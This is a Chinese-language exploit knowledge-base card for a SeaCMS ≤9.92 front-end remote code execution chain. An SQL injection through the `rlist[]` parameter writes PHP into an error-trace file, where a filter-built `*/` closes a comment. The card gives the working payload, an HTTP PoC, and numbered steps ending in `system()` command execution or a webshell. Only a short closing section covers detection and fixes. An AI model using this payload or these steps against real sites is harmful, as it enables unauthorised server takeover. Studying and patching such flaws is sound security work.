---
id: web-php-rce-seacms-comment-rlist-sql-error-trace-comment-breakout
title: SeaCMS 前台 comment/api 的 rlist 变量覆盖 SQL 注入：报错写入 data/mysqli_error_trace.php，借过滤器删除 hex 把 *hex/ 拼成 */ 闭合注释执行 PHP
type: scenario
domain: web
path: web/php/rce
technique: seacms-rlist-var-overwrite-sqli-error-trace-comment-breakout
tags:
- php
- seacms
- cms
- variable-overwrite
- sqli
- error-based
- file-write
- comment-breakout
- rce
- front-end
affected_versions: SeaCMS <= 9.92（原文标题标注，9.98 已修复）
cve: []
severity: high
confidence: high
status: verified
created: '2026-12-14'
updated: '2026-12-14'
verification:
  verified_by: V1275
  verified_at: '2026-12-14T22:23:59+08:00'
  notes: 已对照原文及 7 张图核对：filter.inc 先注册后 common.php 检查且漏 _SESSION/_FILES、comment/api 的 ReadData/$rlist、Readmlist 的 str_ireplace 列表（含 hex 与 /*、*/ 删除）、Readrlist 的 id in ($ids) 无引号拼接、Execute→DisplayError 写 data/mysqli_error_trace.php 的 <?php /* ... */ ?> 注释体、payload *hex/assert($_POST[1]);?> 清洗后拼成 */ 闭合注释（图 07 报错 SQL 实见 id in (*/assert($_POST[1]);?>)）均与原文一致；原文第二请求用 ?_=phpinfo(); 与 payload 参数名不一致，卡内已注明；affected_versions 取自原文标题与 9.98 已修复说明；无来源字段，路径合法。未验证点：PoC 未复跑。
url: /docs/web/php/rce/web-php-rce-seacms-comment-rlist-sql-error-trace-comment-breakout/
draft: false
kb_aliases:
- SeaCMS 前台 getshell
- rlist 变量覆盖
- mysqli_error_trace.php 写马
- SQL 报错写入 PHP 文件
- 注释闭合 assert
- '*hex/ 过滤绕过'
- sea_comment 注入
---

## 一句话结论

SeaCMS ≤9.92 的前台评论接口 `comment/api/index.php` 在 `require common.php` 时先按 `_GET/_POST/_COOKIE` 把请求键注册为全局变量、后做变量名黑名单检查，攻击者可直接用 `rlist[]=` 控制全局 `$rlist`；`ReadData` 把它交给 `Readrlist`，后者将 `implode(',', $rlist)` 不加引号拼进 `WHERE ... id in ($ids)` 造成 SQL 注入；查询出错时 `DisplayError` 把错误信息和 SQL 语句追加写入 `data/mysqli_error_trace.php` 的 `<?php /* ... */ ?>` 注释里，payload 用 `*hex/assert($_POST[1]);?>` 让过滤器的 `str_ireplace('hex','')` 删除 `hex` 后拼出 `*/`，闭合注释并执行 `assert`，访问该 trace 文件即执行任意 PHP 拿 shell。

## 原理

- **变量注册先于检查**：`include/filter.inc.php` 先 `foreach (array('_GET','_POST','_COOKIE') as $r) { foreach ($$r as $k => $v) ${$k} = _FilterAll($k,$v); }` 把请求参数注册成全局变量；`include/common.php` 之后才用 `m_eregi('^(cfg_|GLOBALS|_GET|_POST|_COOKIE|_REQUEST|_SERVER)', $k)` 检查非法键名（且漏掉 `_SESSION/_FILES`）。因此 `rlist[]=...` 这种普通键在检查前就已经变成全局 `$rlist`，评论接口内部直接使用该全局。
- **注入点**：`comment/api/index.php` 的 `ReadData` 里 `$x = implode(',', $rlist); $ret[1] = Readrlist($x, 1, 10000);`；`Readrlist($ids,...)` 构造 `SELECT id,uid,username,... FROM sea_comment WHERE m_type=$type AND id in ($ids) ORDER BY id DESC`，`$ids` 没有引号包裹，直接拼接。
- **过滤器与自造闭合符**：`Readmlist` 先用 `str_ireplace` 黑名单清洗全局 `$rlist`，其中包含 `str_ireplace('*/', '', ...)`、`str_ireplace('/*', '', ...)` 以及 `str_ireplace('hex', '', ...)`。payload `*hex/assert($_POST[1]);?>` 中不含字面 `*/`，清洗时 `*/` 规则不命中；随后 `hex` 规则把中间的 `hex` 删掉，前后字符拼成 `*/assert($_POST[1]);?>`——过滤器自己制造了注释闭合符。
- **报错落盘**：`Execute()` 在 `mysqli_query` 失败时调用 `DisplayError(mysqli_error()."<br />Error sql: <font color='red'>".$this->queryString."</font>")`；`DisplayError` 把消息追加写入 `data/mysqli_error_trace.php`，格式为 `<?php /*\r\n ...{$savemsg}... \r\n*/ ?>`。错误信息里带着我们注入的 SQL 片段，因此 `*/assert(...);?>` 会出现在文件里。
- **执行**：`*/` 闭合 `<?php /*` 注释，`assert($_POST[1]);` 成为真正的 PHP 代码，`?>` 结束 PHP 段，文件末尾原有的 `*/ ?>` 退化为普通文本。访问 `/data/mysqli_error_trace.php` 并传入 `1=<PHP 代码>`，`assert` 执行该代码（原文截图用 phpinfo 验证；`assert` 字符串求值需要 PHP 5.x/7.x 且 `zend.assertions=1`）。
- **为什么成立**：注册顺序颠倒让请求参数直达内部全局；SQL 拼接无引号导致报错可控；错误日志落在 Web 可访问的 `.php` 文件里且用注释包裹，过滤器的多组替换互相干扰，使攻击者能拼出原本被过滤的 `*/`。
- **边界**：目标需为 SeaCMS ≤9.92（9.98 已修复）；`data/` 目录可写且 `mysqli_error_trace.php` 可访问；PHP 支持 assert 字符串求值（PHP 7.2 起弃用、PHP 8 移除，可改用 `eval`/`system` 等不被过滤的写法，但需同样解决语法）。

## 触发条件

- SeaCMS ≤9.92，`comment/api/index.php` 可未授权访问，`include/common.php` 的“先注册后检查”逻辑存在。
- `data/` 目录对 Web 进程可写，`data/mysqli_error_trace.php` 可通过 HTTP 访问。
- SQL 执行失败会进入 `DisplayError` 并写 trace 文件（默认行为）。
- PHP 环境支持 payload 所用函数（assert 字符串求值或等价代码执行函数）。

## 利用步骤

1. 确认版本与路由：访问 `/comment/api/index.php?gid=1&page=2` 正常返回评论 JSON。
2. 发送注入 payload：`/comment/api/index.php?gid=1&page=2&rlist[]=*hex/assert($_POST[1]);?>`（`>` 可 URL 编码为 `%3E`）。
3. `Readmlist` 清洗后 `$rlist` 变为 `*/assert($_POST[1]);?>`；`Readrlist` 把它拼进 `id in (...)` 触发 SQL 语法错误。
4. `DisplayError` 将错误与 SQL 写入 `data/mysqli_error_trace.php`，文件内出现 `*/assert($_POST[1]);?>`，注释被闭合。
5. 请求 `/data/mysqli_error_trace.php`，POST `1=phpinfo();` 验证代码执行（原文截图用 `?_=phpinfo();`，参数名需与 payload 中的 `$_POST[1]`/`$_GET[_]` 保持一致）。
6. 把 `phpinfo();` 换成 `system($_POST['c']);` 或写一句话木马，获取命令执行/webshell。
7. 修复验证：升级到 9.98+，或把变量检查提前、SQL 参数化、错误日志移出 Web 目录后，payload 不再生效。

## PoC

```http
GET /seacms992/comment/api/index.php?gid=1&page=2&rlist[]=*hex/assert($_POST[1]);?%3E HTTP/1.1
Host: target

POST /seacms992/data/mysqli_error_trace.php HTTP/1.1
Host: target
Content-Type: application/x-www-form-urlencoded

1=phpinfo();
```

响应中可见 SQL 错误 `... id in (*/assert($_POST[1]);?>) ORDER BY id DESC`，证明过滤器把 `*hex/` 拼成了 `*/`；随后 trace 文件执行 `assert`，phpinfo 正常回显（原文截图 PHP 5.6.40）。

## 变体与关联

- **注释闭合类**：[[web-php-rce-xinhu-flowaction-inputaction-generated-mode-file-comment-breakout]]（后台配置生成 mode_*Action.php 时注释闭合注入 eval）；本卡是 SQL 报错日志 + 过滤器替换自造闭合符。
- **变量覆盖类**：[[web-php-var-overwrite-superglobal-key-cookie-isset-globals-bypass]]（超全局名作键/同名 Cookie 绕过黑名单）、[[web-php-seacms-variable-override-session-admin-hashstr-getshell]]（同 CMS 的 `_SESSION` 覆盖进后台）、[[web-php-request-order-post-shadow-request-filter-get-bypass]]（request_order 遮蔽）。
- **报错写文件类**：PHP 错误日志投毒写 shell 见 [[web-php-file-inclusion-php-error-log-poisoning-webshell]]、[[web-php-file-inclusion-user-ini-timezone-error-log-webshell]]；本卡是应用把 SQL 错误主动写入 `.php` 文件。
- **变体方向**：过滤器删除/替换其他关键字（如 `updatexml`→`update`、`outfile`→`out`）也可用来拼接出被过滤的片段；若 `data/` 不可写或 trace 文件不在 Web 目录，可改走 `INTO OUTFILE`/日志包含等落点。

## 检测与防御

- **代码审计**：搜索“先 `foreach ${$k}` 注册、后检查变量名”的公共文件；搜索 SQL 拼接点（`id in ($ids)` 一类无引号拼接）；搜索把 `mysqli_error`/`queryString` 写入 `.php` 文件的错误处理函数。
- **修复**：变量注册前先做键名白名单并拒绝 `_` 前缀/超全局名；SQL 全部参数化或强制整型化；错误日志写到 Web 根目录之外且用 `.log` 后缀，绝不在 `.php` 文件里用注释包裹错误内容；关闭生产环境错误详情。
- **加固/检测**：WAF 拦截 `rlist[]`、`*hex/`、`*/` 等特征；监控 `data/mysqli_error_trace.php` 等错误日志文件的内容变化与访问；升级 SeaCMS 至修复版本，PHP 升级到 8 移除 assert 字符串求值。
